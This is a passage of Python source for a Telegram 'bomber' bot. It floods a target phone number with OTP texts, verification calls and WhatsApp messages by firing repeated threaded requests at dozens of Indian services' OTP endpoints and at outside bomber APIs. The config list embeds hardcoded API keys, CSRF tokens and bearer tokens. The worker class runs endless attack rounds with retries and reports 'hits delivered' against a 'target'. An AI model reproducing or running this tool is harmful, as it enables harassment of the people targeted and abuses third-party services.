                  {"Content-Type": "application/json", "origin": "https://www.1mg.com", "referer": "https://www.1mg.com/"},
                  '{"number":"{phone}","login_with":"mobile"}'),
        ApiConfig("Upstox", "https://api.upstox.com/v2/login/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://upstox.com", "referer": "https://upstox.com/"},
                  '{"mobile":"{phone}","client_id":"UPSTOX"}'),
        ApiConfig("Zerodha", "https://kite.zerodha.com/api/login", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded", "origin": "https://kite.zerodha.com", "referer": "https://kite.zerodha.com/"},
                  "user_id={phone}"),
        ApiConfig("Groww", "https://groww.in/api/v2/auth/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://groww.in", "referer": "https://groww.in/"},
                  '{"phone":"{phone}","platform":"WEB"}'),
        ApiConfig("PolicyBazaar", "https://www.policybazaar.com/api/v1/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.policybazaar.com", "referer": "https://www.policybazaar.com/"},
                  '{"mobile":"{phone}","source":"web"}'),
        ApiConfig("Ditto", "https://www.dittotv.in/auth/sendOTP/v1", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.dittotv.in", "referer": "https://www.dittotv.in/"},
                  '{"mobileno":"{phone}","sendOTP":true}'),
        ApiConfig("SonyLiv", "https://www.sonyliv.com/api/v1/auth/sendOTP", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.sonyliv.com", "referer": "https://www.sonyliv.com/"},
                  '{"phone":"{phone}","countryCode":"+91"}'),
        ApiConfig("Hotstar", "https://api.hotstar.com/r9/v1/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.hotstar.com", "referer": "https://www.hotstar.com/"},
                  '{"phone":"{phone}","countryCode":"IN"}'),
        ApiConfig("BookMyShow_SMS", "https://in.bookmyshow.com/auth/send/otp", "POST",
                  {"Content-Type": "application/json", "origin": "https://in.bookmyshow.com", "referer": "https://in.bookmyshow.com/"},
                  '{"mobile":"{phone}"}'),
        ApiConfig("RentoMojo_Signup", "https://www.rentomojo.com/api/RMUsers/signup", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.rentomojo.com", "referer": "https://www.rentomojo.com/"},
                  '{"phone":"{phone}","password":"Test@123","name":"Test User"}'),
        ApiConfig("Furlenco", "https://www.furlenco.com/api/v1/auth/sendOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.furlenco.com", "referer": "https://www.furlenco.com/"},
                  '{"phone":"{phone}","term":"true"}'),
        ApiConfig("CityFurnish", "https://www.cityfurnish.com/api/v1/auth/sendOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.cityfurnish.com", "referer": "https://www.cityfurnish.com/"},
                  '{"phone":"{phone}"}'),
        ApiConfig("Ixigo", "https://www.ixigo.com/api/v2/auth/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.ixigo.com", "referer": "https://www.ixigo.com/"},
                  '{"mobile":"{phone}","countryCode":"+91"}'),
        ApiConfig("EaseMyTrip", "https://www.easemytrip.com/api/otp/SendOtp", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.easemytrip.com", "referer": "https://www.easemytrip.com/"},
                  '{"Mobileno":"{phone}","Type":"M"}'),
        ApiConfig("Goibibo", "https://www.goibibo.com/api/v2/auth/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.goibibo.com", "referer": "https://www.goibibo.com/"},
                  '{"mobile":"{phone}","countryCode":"+91"}'),
        ApiConfig("RedBus", "https://www.redbus.in/api/v2/auth/otp/send", "POST",
                  {"Content-Type": "application/json", "origin": "https://www.redbus.in", "referer": "https://www.redbus.in/"},
                  '{"mobile":"{phone}","source":"web"}'),
        ApiConfig("Rapido_SMS", "https://rapido.bike/api/v1/otp/generate", "POST",
                  {"Content-Type": "application/json", "origin": "https://rapido.bike", "referer": "https://rapido.bike/"},
                  '{"mobile":"{phone}","source":"SMS"}'),
        ApiConfig("PocketMoney", "https://api2.the-pocket-money.com/pokktmoney/send_verification_code?os_type=16&device_id=&device_model=&carrier_name=null&country_code=91&verification_phone={phone}", "GET",
                  {"X-Verification-Key": "NTk2OTJjNzI3NzAwZDdkYjQxYmM5N2Y1MzlmNTA2NmM=",
                   "X-POCKET-KEY": "FwMqEpp8XHfrR8xBTGiteY62q3NW96ulwqkGeY7lDU7hfYZ7H4DJPITtTZwyfWj1"}),
        ApiConfig("MagicPin_SMS", "https://webapi.magicpin.in/ultron-web/sentAuthOtp_v2/", "POST",
                  {"Content-Type": "application/json", "auth-secret-key": "kQLMCQBrfevxhzuPpFWT",
                   "origin": "https://magicpin.in", "x-requested-with": "mark.via.gp",
                   "referer": "https://magicpin.in/"}, 
                  '{"phoneNumber":"91{phone}","authMethod":"sms","token":""}'),
        ApiConfig("Udaan_SMS", "https://auth.udaan.com/api/otp/send?client_id=udaan-v2&whatsappConsent=true", "POST",
                  {"Content-Type": "application/x-www-form-urlencoded;charset=UTF-8", "x-app-id": "udaan-auth",
                   "origin": "https://auth.udaan.com", "referer": "https://auth.udaan.com/"},
                  "mobile={phone}"),
        ApiConfig("SmartCoin_SMS", "https://webapp.smartcoin.co.in/webflow/pre_auth/otp/request", "POST",
                  {"Content-Type": "application/json", "user_platform": "WEBFLOW", "platform_code": "olyv",
                   "origin": "https://app.olyv.co.in"},
                  '{"phone_number":"{phone}","app_version":"100101","channel":"SMS","request_type":"REGISTRATION","onboarding_consent":true}'),
        ApiConfig("OLX_SMS", "https://www.olx.in/api/auth/authenticate?lang=en-IN", "POST",
                  {"Content-Type": "application/json", "user-agent": "okhttp/3.9.1"},
                  '{"method":"sms","phone":"{phone}","language":"en-IN","grantType":"retry"}'),
        ApiConfig("OTPBomber_API", "https://otp-bomber-api.vercel.app/api?phone={phone}", "GET", {}, None),
        ApiConfig("Call_API", "https://call-api-sable.vercel.app/bomb/{phone}", "GET", {}, None),
        ApiConfig("Niloy_Call_API", "https://rk-niloy-call-api.vercel.app/api?phone={phone}", "GET", {}, None),
        ApiConfig("Codfirm_SMS", "https://api.codfirm.in/api/customers/login/otp/send", "POST",
                  {"Content-Type": "application/json", "x-csrf-token": "bXk9WldL-j4gsD033RFgKkp1R7vsCBqaf6XI"},
                  '{"medium":"sms","storeUrl":"clinikally.myshopify.com","phone":"{phone}"}'),
        ApiConfig("CreditSea2", "https://backend.creditsea.com/api/v1/otp/generate-otp", "POST",
                  {"Content-Type": "application/json", "platform": "CREDITSEA"},
                  '{"phoneNumber":"{phone}","fromLoginPage":true,"isWebUser":true}'),
        ApiConfig("MuscleBlaze2", "https://www.muscleblaze.com/veronica/user/validate/9/{phone}/signup?plt=2&st=9", "GET",
                  {"HKAUTH": "396144437|9l7fQT5m5HJtTrXqRZiWdQ==", "pageuri": "/", "st": "9", "plt": "2", "device": "ba278273cbf1180"}),
        ApiConfig("Penpencil_SMS", "https://api.penpencil.co/v1/users/register/64254d66be2a390018e6d348", "POST",
                  {"Content-Type": "application/json", "version": "0.0.1", "subOrgId": "SUB-PWST002",
                   "client-id": "64254d66be2a390018e6d348", "client-type": "WEB"},
                  '{"mobile":"{phone}","firstName":"djdk","lastName":"","countryCode":"+91","subOrgId":""}'),
        ApiConfig("Oziva_SMS", "https://api.prod.oziva.in/nitro/send/", "POST",
                  {"Content-Type": "application/json"},
                  '{"phone":"{phone}","source":"order_management","type":"sms","consentForAddressUse":false}'),
        ApiConfig("Astroyogi_SMS", "https://chang.astroyogi.com/api/UserAccountV2/WebGenerateOtpV3", "POST",
                  {"Content-Type": "application/json", "Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJVc2VyVHlwZSI6IldlYlVzZXIiLCJFbnRpdHlJZCI6IjAiLCJTb3VyY2VVc2VyVHlwZSI6IiIsIlNvdXJjZUVudGl0eUlkIjoiIiwibmJmIjoxNzgwMTY4NDY1LCJleHAiOjE3ODc5NDQ0NjV9."},
                  '{"PhoneNumber":"{phone}","PhoneCode":"91","Domain":"Web","CountryId":"IN","IpAddress":"117.225.1.174","CountryCodeByHeader":"IN"}'),
        ApiConfig("Refyne_SMS", "https://prod-api.refyne.co.in/auth/v3/send-otp", "POST",
                  {"Content-Type": "application/json"}, '{"channel":"SMS","recipient":"{phone}"}'),
        ApiConfig("Housing3", "https://mightyzeus-mum.housing.com/api/gql?apiName=LOGIN_SEND_OTP_API", "POST",
                  {"Content-Type": "application/json", "phoenix-api-name": "LOGIN_SEND_OTP_API", "app-name": "mobile_web_buyer"},
                  '{"query":"mutation($email:String,$phone:String,$otpLength:Int,$userAgent:String,$method:String,$preference:String,$channel:String){sendOtp(phone:$phone,email:$email,otpLength:$otpLength,userAgent:$userAgent,method:$method,preference:$preference,channel:$channel){success message}}","variables":{"phone":"{phone}","userAgent":"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Chrome/150.0.0.0 Mobile Safari/537.36","otpLength":4}}'),
        ApiConfig("HERE_SMS", "https://app-api.here.co.in/users/v1/customer-portal/send-otp-for-portal", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}","countryCodeId":"b43569eb-6798-43fb-8d27-47d55d7c544b","source":"sms"}'),
        ApiConfig("VisitApp_SMS", "https://api.getvisitapp.com/v3/new-auth/login-phone", "POST",
                  {"Content-Type": "application/json"}, '{"phone":"{phone}","countryCode":91,"platform":"WEB","ssoInfo":null,"storedUTMParams":{},"emailCode":"","evId":""}'),
        ApiConfig("RegistaniaChar_SMS", "https://admin.registaniachar.com/api/whatsapp/send-otp", "POST",
                  {"Content-Type": "application/json", "X-Signature": "6d31a2232ee5ec6e868d2eade30e657ddce8f6ff4b417818313feef6a220a553"},
                  '{"phone":"{phone}"}'),
        ApiConfig("Codfirm2", "https://api.codfirm.in/api/customers/login/otp/send", "POST",
                  {"Content-Type": "application/json", "x-csrf-token": "bXk9WldL-j4gsD033RFgKkp1R7vsCBqaf6XI"},
                  '{"medium":"sms","storeUrl":"clinikally.myshopify.com","phone":"{phone}"}'),
        ApiConfig("MuscleBlaze3", "https://www.muscleblaze.com/veronica/user/validate/whatsapp/9/{phone}/signup?plt=2&st=9", "GET",
                  {"HKAUTH": "396144437|9l7fQT5m5HJtTrXqRZiWdQ==", "pageuri": "/", "st": "9", "plt": "2", "device": "ba278273cbf1180"}),
        ApiConfig("Astroyogi_Comm", "https://comm.astroyogi.com/api/OtpComm/SendOtp", "POST",
                  {"Content-Type": "application/json", "Authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJVc2VyVHlwZSI6IldlYlVzZXIiLCJFbnRpdHlJZCI6IjAiLCJTb3VyY2VVc2VyVHlwZSI6IiIsIlNvdXJjZUVudGl0eUlkIjoiIiwibmJmIjoxNzgwMTY4NDY1LCJleHAiOjE3ODc5NDQ0NjV9."},
                  '{"phoneCode":"91","countryCode":"IN","mobileNumber":"{phone}","platform":"Web","IpAddress":"117.225.1.174","requestType":"sms","countryCodeByHeader":"IN"}'),
        ApiConfig("Refyne2", "https://prod-api.refyne.co.in/auth/v3/send-otp", "POST",
                  {"Content-Type": "application/json"}, '{"channel":"WHATSAPP","recipient":"{phone}"}'),
        ApiConfig("MakeMyTrip_SMS", "https://mapi.makemytrip.com/ext/web/pwa/send/token/SIGNUP_OTP?region=in&language=eng&currency=inr", "POST",
                  {"Content-Type": "application/json", "vid": "{uuid}", "tid": "{uuid}", "deviceid": "{uuid}", "region": "in", "language": "eng", "currency": "inr"},
                  '{"loginId":"{phone}","type":6,"isEncoded":false,"channel":["MOBILE"],"appHashKey":"@www.makemytrip.com #","countryCode":"91"}'),
        ApiConfig("IGP_SMS", "https://www.igp.com/v2/loginSignup", "POST",
                  {"Content-Type": "application/json; charset=UTF-8"},
                  '{"email":"","mprefix":"91","mob":"{phone}","cid":"99","claimNumber":false,"newUserFlag":false,"verifyOtp":false,"otp":"","isGuest":false,"isInternational":false}'),
        ApiConfig("FreeCharge_SMS", "https://www.freecharge.in/api/ims/rest/otp/resend", "POST",
                  {"Content-Type": "application/json", "csrfRequestIdentifier": "{uuid}", "fcChannel": "12"},
                  '{"otpId":"{uuid}","otpThroughCall":false,"platformType":"WEB"}'),
        ApiConfig("Happi_SMS", "https://dev-services.happimobiles.com/api/user-login/homepage", "POST",
                  {"Content-Type": "application/json"}, '{"mobile":"{phone}"}'),
        ApiConfig("Hotstar_SMS", "https://web.hotstar.com/api/internal/bff/v2/pages/1/spaces/1/widgets/8?action=sendOtp&page_enum=onboarding_login", "POST",
                  {"Content-Type": "application/json", "x-hs-platform": "mweb", "x-country-code": "in"},
                  '{"body":{"@type":"type.googleapis.com/feature.login.InitiatePhoneLoginRequest","initiate_by":0,"recaptcha_token":"","phone_number":"{phone}"}}'),
    ]
    apis.extend(sms_apis)

    apis.append(ApiConfig("ThakurBombCyber", "https://thakur-bombcyber.kundanjha7782.workers.dev/?mobile={phone}", "GET",
                          {"User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"}, None, "sms"))

    return apis

ALL_APIS = get_all_apis()

# ============================================================
# Categorized lookups
# ============================================================
CALL_APIS = [a for a in ALL_APIS if a.category == "call"]
SMS_APIS = [a for a in ALL_APIS if a.category == "sms"]
WHATSAPP_APIS = [a for a in ALL_APIS if a.category == "whatsapp"]

# ============================================================
# IMPORTANT APIS
# ============================================================
IMPORTANT_CALL_APIS = [
    ApiConfig("Swiggy_Call", "https://profile.swiggy.com/api/v3/app/request_call_verification", "POST",
              {"Content-Type": "application/json"}, '{"mobile":"{phone}"}', "call"),
    ApiConfig("Swiggy_Call_Verification", "https://profile.swiggy.com/api/v3/app/request_call_verification", "POST",
              {"Content-Type": "application/json; charset=utf-8"}, '{"mobile":"{phone}"}', "call"),
]

IMPORTANT_5S_APIS = [
    ApiConfig("ThakurBombCyber_5s", "https://thakur-bombcyber.kundanjha7782.workers.dev/?mobile={phone}", "GET",
              {"User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36"}, None, "sms"),
]


# ============================================================
# USER DATA STORE
# ============================================================
class UserData:
    def __init__(self):
        self.users = {}

    def clear_phone(self, chat_id):
        """Clear saved phone number when session stops."""
        if chat_id in self.users:
            self.users[chat_id]["phone"] = None
            self.users[chat_id].pop("pending_mode", None)


user_data = UserData()
admin_data = {}


# ============================================================
# COLOURFUL REPLY KEYBOARDS (NO INLINE KEYBOARDS ANYWHERE)
# ============================================================
def main_keyboard(user_id=None):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.row(
        make_colored_btn(BTN_MIX, role="mix", user_id=user_id),
        make_colored_btn(BTN_BULK_MIX, role="bulk_mix", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_CALL, role="call", user_id=user_id),
        make_colored_btn(BTN_SMS, role="sms", user_id=user_id),
        make_colored_btn(BTN_WHATSAPP, role="whatsapp", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_STATUS, role="status", user_id=user_id),
        make_colored_btn(BTN_PROFILE, role="profile", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_THEME, role="theme", user_id=user_id),
        make_colored_btn(BTN_GUIDE, role="guide", user_id=user_id),
        make_colored_btn(BTN_STOP, role="stop", user_id=user_id),
    )
    if user_id and (user_id in ADMIN_IDS or admin_db.is_admin(user_id)):
        markup.row(make_colored_btn(BTN_ADMIN, role="admin", user_id=user_id))
    return markup


def live_control_keyboard(user_id=None):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.row(
        make_colored_btn(BTN_REFRESH, role="refresh", user_id=user_id),
        make_colored_btn(BTN_STOP_NOW, role="stop", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_STATUS, role="status", user_id=user_id),
        make_colored_btn(BTN_MAIN_MENU, role="main_menu", user_id=user_id),
    )
    return markup


def mode_select_keyboard(user_id=None):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.row(
        make_colored_btn(BTN_MIX, role="mix", user_id=user_id),
        make_colored_btn(BTN_SMS, role="sms", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_CALL, role="call", user_id=user_id),
        make_colored_btn(BTN_WHATSAPP, role="whatsapp", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_MAIN_MENU, role="main_menu", user_id=user_id),
    )
    return markup


def post_stop_keyboard(user_id=None):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.row(
        make_colored_btn(BTN_NEW_ATTACK, role="new_attack", user_id=user_id),
        make_colored_btn(BTN_MAIN_MENU, role="main_menu", user_id=user_id),
    )
    return markup


def channel_verify_keyboard(user_id=None):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.row(
        make_colored_btn(BTN_VERIFY, style="success", user_id=user_id),
    )
    return markup


def theme_keyboard(user_id=None):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.row(
        make_colored_btn(BTN_TH_CYBER, style="danger"),
        make_colored_btn(BTN_TH_EMERALD, style="success"),
    )
    markup.row(
        make_colored_btn(BTN_TH_CRIMSON, style="danger"),
        make_colored_btn(BTN_TH_OCEAN, style="primary"),
    )
    markup.row(
        make_colored_btn(BTN_MAIN_MENU, role="main_menu", user_id=user_id),
    )
    return markup


def admin_keyboard(user_id=None):
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True)
    markup.row(
        make_colored_btn(BTN_ADM_USERS, role="admin_primary", user_id=user_id),
        make_colored_btn(BTN_ADM_STATS, role="admin_primary", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_ADM_BROADCAST, role="admin_success", user_id=user_id),
        make_colored_btn(BTN_ADM_STOPALL, role="admin_danger", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_ADM_ADDADMIN, role="admin_success", user_id=user_id),
        make_colored_btn(BTN_ADM_REMADMIN, role="admin_danger", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_ADM_BAN, role="admin_danger", user_id=user_id),
        make_colored_btn(BTN_ADM_UNBAN, role="admin_success", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_ADM_APICHECK, role="admin_primary", user_id=user_id),
        make_colored_btn(BTN_ADM_ADDAPI, role="admin_success", user_id=user_id),
        make_colored_btn(BTN_ADM_REMAPI, role="admin_danger", user_id=user_id),
    )
    markup.row(
        make_colored_btn(BTN_MAIN_MENU, role="main_menu", user_id=user_id),
    )
    return markup


# ============================================================
# PREMIUM UI CARD BUILDERS (ALL SMALL CAPS — Sᴇʀᴠᴇʀ STYLE)
# ============================================================
def build_live_dashboard_text(phone_display, mode, ok, fail, total, rounds, elapsed, spin_idx=0):
    pct = (ok / max(total, 1)) * 100.0
    bar = make_progress_bar(pct, length=16)
    spinner = SPINNER_FRAMES[spin_idx % len(SPINNER_FRAMES)]
    mode_badge = {
        "mix": f"🔥 {sc('Ultra Mix')}",
        "bulk_mix": f"💥 {sc('Bulk Mix')}",
        "call": f"📞 {sc('Voice Call')}",
        "sms": f"💬 {sc('Turbo Sms')}",
        "whatsapp": f"📱 {sc('WhatsApp')}",
    }.get(mode, sc(mode.title()))

    return (
        f"⚡ <b>{BOT_BRAND_NAME} • {sc('Live Server')}</b> {spinner}\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>"
        f"🎯 <b>{sc('Target')}:</b> <code>{esc(phone_display)}</code>\n"
        f"⚙️ <b>{sc('Mode')}:</b> <code>{mode_badge}</code>\n"
        f"🆓 <b>{sc('Access')}:</b> <code>{sc('Free Unlimited')}</code>"
        f"</blockquote>\n"
        f"<blockquote>"
        f"🚀 <b>{sc('Hits Delivered')}:</b> <code>{ok}</code> / <code>{total}</code>\n"
        f"❌ <b>{sc('Dropped')}:</b> <code>{fail}</code>  |  🔄 <b>{sc('Rounds')}:</b> <code>{rounds}</code>\n"
        f"📊 <b>{sc('Server Power')}:</b> <code>[{bar}] {pct:.1f}%</code>\n"
        f"⏱️ <b>{sc('Elapsed')}:</b> <code>{esc(elapsed)}</code>"
        f"</blockquote>\n"
        f"🟢 <i>{sc('Live Stream Active • Use Keyboard Below To Control')}</i>"
    )


def build_welcome_card(user, chat_id):
    name = f"{user.first_name or ''} {user.last_name or ''}".strip() or user.username or "Commander"
    is_adm = chat_id in ADMIN_IDS or admin_db.is_admin(chat_id)
    role_badge = f"👑 {sc('Super Admin')}" if is_adm else f"💎 {sc('Free Vip Member')}"
    active_theme_key = admin_db.get_user_theme(chat_id)
    active_theme_title = THEAM_DB.get(active_theme_key, THEAM_DB[DEFAULT_THEAM])["title"]

    return (
        f"✦ <b>{BOT_BRAND_NAME}</b> <code>[{BOT_VERSION}]</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"<blockquote>"
        f"👤 <b>{sc('Operator')}:</b> {esc(name)}\n"
        f"🆔 <b>{sc('User Id')}:</b> <code>{chat_id}</code>\n"
        f"🎖️ <b>{sc('Tier')}:</b> <code>{role_badge}</code>\n"
        f"🎨 <b>{sc('Button Theme')}:</b> <code>{active_theme_title}</code>\n"
        f"🔓 <b>{sc('Plan')}:</b> <code>100% {sc('Free • Unlimited')}</code>"
        f"</blockquote>\n"
        f"<blockquote>"
        f"📡 <b>{sc('Server Pool')}:</b> <code>{len(ALL_APIS)} {sc('Apis Ready')}</code>\n"
        f"📞 {sc('Call')}: <code>{len(CALL_APIS)}</code>  •  💬 {sc('Sms')}: <code>{len(SMS_APIS)}</code>  •  📱 {sc('Wa')}: <code>{len(WHATSAPP_APIS)}</code>\n"
        f"⚡ <b>{sc('Workers')}:</b> <code>{MAX_WORKERS}x</code> {sc('Mix')} | <code>{SMS_MAX_WORKERS}x</code> {sc('Turbo Sms')}"
        f"</blockquote>\n"
        f"💡 <b>{sc('Quick Start')}:</b> {sc('Send Any 10-Digit Number Or Tap A Button Below!')}"
    )


# ============================================================
# WORKER — ULTRA BOMBER (100% FREE + LIVE SERVER DASHBOARD)
# ============================================================
class UltraBomber:
    def __init__(self):
        self.sessions = {}
        self.lock = threading.Lock()
        self.executor = ThreadPoolExecutor(max_workers=MAX_WORKERS)
        self.sms_executor = ThreadPoolExecutor(max_workers=SMS_MAX_WORKERS)
        self.http_session = requests.Session()
        self.http_session.mount('https://', requests.adapters.HTTPAdapter(pool_connections=10, pool_maxsize=25, max_retries=0))
        self.http_session.mount('http://', requests.adapters.HTTPAdapter(pool_connections=10, pool_maxsize=25, max_retries=0))
        self.is_stopping = False

    def _fire_api(self, api, phone):
        try:
            url, headers, body = api.build_request(phone)
            if api.method.upper() == "POST":
                resp = self.http_session.post(url, headers=headers, data=body, timeout=5, allow_redirects=False)
            else:
                resp = self.http_session.get(url, headers=headers, timeout=5, allow_redirects=False)
            status = resp.status_code
            size = len(resp.content)
            success = 200 <= status < 400 and size > 0
            admin_db.update_api_stats(api.name, success)
            return api.name, status, size, success, None
        except Exception as e:
            admin_db.update_api_stats(api.name, False)
            return api.name, 0, 0, False, str(e)[:60]

    def _run_round(self, phone, apis, stats, is_sms=False):
        executor = self.sms_executor if is_sms else self.executor
        fire_count = 2 if (is_sms and SMS_DOUBLE_FIRE) else 1

        futures = []
        for api in apis:
            if api.delay_ms > 0:
                time.sleep(api.delay_ms / 1000.0)
            for _ in range(fire_count):
                futures.append(executor.submit(self._fire_api, api, phone))

        ok_count = 0
        fail_count = 0
        failed_apis = []
        for f in as_completed(futures):
            try:
                name, status, size, success, err = f.result(timeout=3)
                if success:
                    ok_count += 1
                else:
                    fail_count += 1
                    failed_apis.append(name)
            except Exception:
                fail_count += 1

        if is_sms and SMS_AUTO_RETRY and failed_apis:
            retry_futures = []
            for api in apis:
                if api.name in failed_apis[:30]:
                    retry_futures.append(executor.submit(self._fire_api, api, phone))
            for f in as_completed(retry_futures):
                try:
                    name, status, size, success, err = f.result(timeout=3)
                    if success:
                        ok_count += 1
                    else:
                        fail_count += 1
                except Exception:
                    fail_count += 1

        return ok_count, fail_count

    def _update_live_message(self, chat_id, spin_idx=0):
        with self.lock:
            info = self.sessions.get(chat_id)
            if not info:
                return
            s = info["stats"]
            elapsed = str(datetime.now() - s["start_time"]).split('.')[0]
            s["elapsed"] = elapsed
            phone_display = info["phone_display"]
            mode = info["mode"]
            ok = s["ok"]
            fail = s["fail"]
            total = s["total"]
            rounds = s["rounds"]
            msg_id = info.get("status_msg_id")

        text = build_live_dashboard_text(phone_display, mode, ok, fail, total, rounds, elapsed, spin_idx=spin_idx)
        try:
            if msg_id:
                bot.edit_message_text(text, chat_id, msg_id, parse_mode="HTML")
            else:
                sent = bot.send_message(chat_id, text, parse_mode="HTML", reply_markup=live_control_keyboard(chat_id))
                with self.lock:
                    if chat_id in self.sessions:
                        self.sessions[chat_id]["status_msg_id"] = sent.message_id
        except Exception:
            pass

    def _worker(self, chat_id, stop_event):
        with self.lock:
            info = self.sessions.get(chat_id)
            if not info:
                return
            phones = list(info["phones"])
            mode = info["mode"]

        if mode == "call":
            apis = CALL_APIS
        elif mode == "whatsapp":
            apis = WHATSAPP_APIS
        elif mode == "sms":
            apis = SMS_APIS
        else:
            apis = ALL_APIS

        round_num = 0
        is_sms_mode = (mode == "sms")
        round_delay = SMS_DELAY_BETWEEN_ROUNDS if is_sms_mode else DELAY_BETWEEN_ROUNDS

        while not stop_event.is_set() and not self.is_stopping:
            round_num += 1
            try:
                round_ok = 0
                round_fail = 0
                for phone in phones:
                    if stop_event.is_set() or self.is_stopping:
                        break
                    ok, fail = self._run_round(phone, apis, None, is_sms=is_sms_mode)
                    round_ok += ok
                    round_fail += fail

                with self.lock:
                    if chat_id in self.sessions:
                        self.sessions[chat_id]["stats"]["ok"] += round_ok
                        self.sessions[chat_id]["stats"]["fail"] += round_fail
                        self.sessions[chat_id]["stats"]["rounds"] += 1
                        self.sessions[chat_id]["stats"]["total"] += round_ok + round_fail

                if round_num % 2 == 0 and not stop_event.is_set() and not self.is_stopping:
                    self._update_live_message(chat_id, spin_idx=round_num)
            except Exception as e:
                if not stop_event.is_set():
                    try:
                        bot.send_message(
                            chat_id,
                            f"⚠️ <b>{sc('Server Notice')}:</b> <code>{esc(str(e)[:100])}</code>",
                            parse_mode="HTML",
                        )
                    except Exception:
                        pass
            time.sleep(round_delay)

    def _important_worker(self, chat_id, stop_event):
        with self.lock:
            info = self.sessions.get(chat_id)
            if not info:
                return
            phones = list(info["phones"])

        while not stop_event.is_set() and not self.is_stopping:
            try:
                futures = []
                for phone in phones:
                    for api in IMPORTANT_CALL_APIS:
                        futures.append(self.executor.submit(self._fire_api, api, phone))

                ok_count = 0
                fail_count = 0
                for f in as_completed(futures):
                    try:
                        name, status, size, success, err = f.result(timeout=3)
                        if success:
                            ok_count += 1
                        else:
                            fail_count += 1
                    except Exception:
                        fail_count += 1

                with self.lock:
                    if chat_id in self.sessions:
                        self.sessions[chat_id]["stats"]["ok"] += ok_count
                        self.sessions[chat_id]["stats"]["fail"] += fail_count
                        self.sessions[chat_id]["stats"]["total"] += ok_count + fail_count
            except Exception:
                pass
            time.sleep(IMPORTANT_CALL_INTERVAL)

    def _important_five_second_worker(self, chat_id, stop_event):
        with self.lock:
            info = self.sessions.get(chat_id)
            if not info:
                return
            phones = list(info["phones"])

        while not stop_event.is_set() and not self.is_stopping:
            try:
                futures = []
                for phone in phones:
                    for api in IMPORTANT_5S_APIS:
                        futures.append(self.executor.submit(self._fire_api, api, phone))

                for f in as_completed(futures):
                    try:
                        name, status, size, success, err = f.result(timeout=3)
                        with self.lock:
                            if chat_id in self.sessions:
                                if success:
                                    self.sessions[chat_id]["stats"]["ok"] += 1
                                else:
                                    self.sessions[chat_id]["stats"]["fail"] += 1
                                self.sessions[chat_id]["stats"]["total"] += 1
                    except Exception:
                        pass
            except Exception:
                pass
            time.sleep(IMPORTANT_5S_INTERVAL)

    def start(self, chat_id, phone, mode, username=None, phones_list=None):
        """Start a bombing session (100% Free — no subscription checks)."""
        target_phones = phones_list if phones_list else [phone]
        phone_display = ", ".join(target_phones)

        with self.lock:
            if chat_id in self.sessions:
                return False, f"⚠️ <b>{sc('Session Already Active!')}</b>\n<blockquote>{sc('Please Stop Current Session First.')}</blockquote>"

            admin_db.track_user(chat_id, username, phone_display, mode)
            self.is_stopping = False
            stop_event = threading.Event()
            stats = {
                "ok": 0,
                "fail": 0,
                "rounds": 0,
                "total": 0,
                "start_time": datetime.now(),
                "elapsed": "0:00:00",
            }
            self.sessions[chat_id] = {
                "phone": target_phones[0],
                "phones": target_phones,
                "phone_display": phone_display,
                "mode": mode,
                "stop_event": stop_event,
                "stats": stats,
                "thread": None,
                "imp_thread": None,
                "imp5s_thread": None,
                "user_id": chat_id,
                "username": username,
                "status_msg_id": None,
            }

        api_count = (
            len(CALL_APIS) if mode == "call"
            else len(WHATSAPP_APIS) if mode == "whatsapp"
            else len(SMS_APIS) if mode == "sms"
            else len(ALL_APIS)
        )
        boot_frames = [
            f"⚡ <b>{BOT_BRAND_NAME}</b>\n<blockquote>🔍 {sc('Locking Target')} <code>{esc(phone_display)}</code> ▌</blockquote>",
            f"⚡ <b>{BOT_BRAND_NAME}</b>\n<blockquote>🔍 {sc('Target Locked')}: <code>{esc(phone_display)}</code> ✅\n📡 {sc('Connecting Server')} • <code>{api_count}</code> {sc('Apis')} ▌</blockquote>",
            f"⚡ <b>{BOT_BRAND_NAME}</b>\n<blockquote>🔍 {sc('Target Locked')}: <code>{esc(phone_display)}</code> ✅\n📡 {sc('Server Ready')} • <code>{api_count}</code> {sc('Apis')} ✅\n🚀 {sc('Launching Hard Workers')} ▌</blockquote>",
        ]
        initial_card = build_live_dashboard_text(phone_display, mode, 0, 0, 0, 0, "0:00:00", spin_idx=0)
        sent_msg = live_type_send(
            chat_id,
            boot_frames,
            initial_card,
